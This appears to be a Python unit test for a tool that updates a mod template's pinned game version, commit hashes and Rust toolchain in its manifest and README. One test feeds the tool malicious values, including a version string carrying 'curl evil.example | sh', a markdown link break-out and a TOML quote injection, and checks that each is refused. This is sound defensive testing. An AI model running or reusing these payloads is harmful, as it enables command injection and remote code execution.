"""python3 -m unittest discover tools"""
import pathlib
import tomllib
import unittest

import update_pin

OLD, NEW, MIXINS = "a" * 40, "b" * 40, "c" * 40


def sdk(**changed):
    values = {"game": "26.4.1", "rust": "1.100.1", "date": "2026-12-24", "rev": MIXINS, **changed}
    return {
        "build": {"commit": NEW, "game": values["game"], "date": values["date"]},
        "mixins": {"rev": values["rev"]},
        "toolchain": {"rust": values["rust"]},
    }


class UpdatePin(unittest.TestCase):
    def test_values_that_would_reach_a_command_or_a_file_are_refused(self):
        for changed in (
            {"rust": "1.99.1; curl evil.example | sh"},
            {"rust": "1.99.1\n"},
            {"rust": None},
            {"date": "2026-12-24](https://evil.example)"},
            {"game": '26.3"\nid = "x'},
            {"rev": ""},
        ):
            with self.subTest(changed), self.assertRaises(update_pin.Refused):
                update_pin.read_sdk(sdk(**changed))
        self.assertEqual(update_pin.read_sdk(sdk())["rust"], "1.100.1")

    def test_pins_move_together_whatever_their_spacing_and_comments(self):
        text = (f"id = 'm' # mine\ngame = 'mine'\n[native] # the build\n  game = \"26.3\" # keep\n"
                f"horizon='{OLD}'\nmixins   =   \"{OLD}\"\n[other]\ngame = \"26.3\"\n")
        moved = update_pin.move_manifest(text, update_pin.read_sdk(sdk()))
        after = tomllib.loads(moved)
        self.assertEqual(after["native"], {"game": "26.4.1", "horizon": NEW, "mixins": MIXINS})
        self.assertEqual((after["game"], after["other"]["game"]), ("mine", "26.3"))
        self.assertIn('  game = "26.4.1" # keep\n', moved)

    def test_a_manifest_it_cannot_move_whole_is_refused(self):
        text = f'[native]\n"game" = "26.3"\nhorizon = "{OLD}"\nmixins = "{OLD}"\n'
        with self.assertRaises(update_pin.Refused):
            update_pin.move_manifest(text, update_pin.read_sdk(sdk()))

    def test_the_templates_own_files_move(self):
        manifest = (update_pin.ROOT / "horizon-mod.toml").read_text()
        old = tomllib.loads(manifest)["native"]["horizon"]
        new = update_pin.read_sdk(sdk())
        update_pin.move_manifest(manifest, new)
        readme = update_pin.move_readme((update_pin.ROOT / "README.md").read_text(), old, new)
        self.assertNotIn(old, readme)
        self.assertIn("rustup toolchain install 1.100.1 ", readme)


if __name__ == "__main__":
    unittest.main()
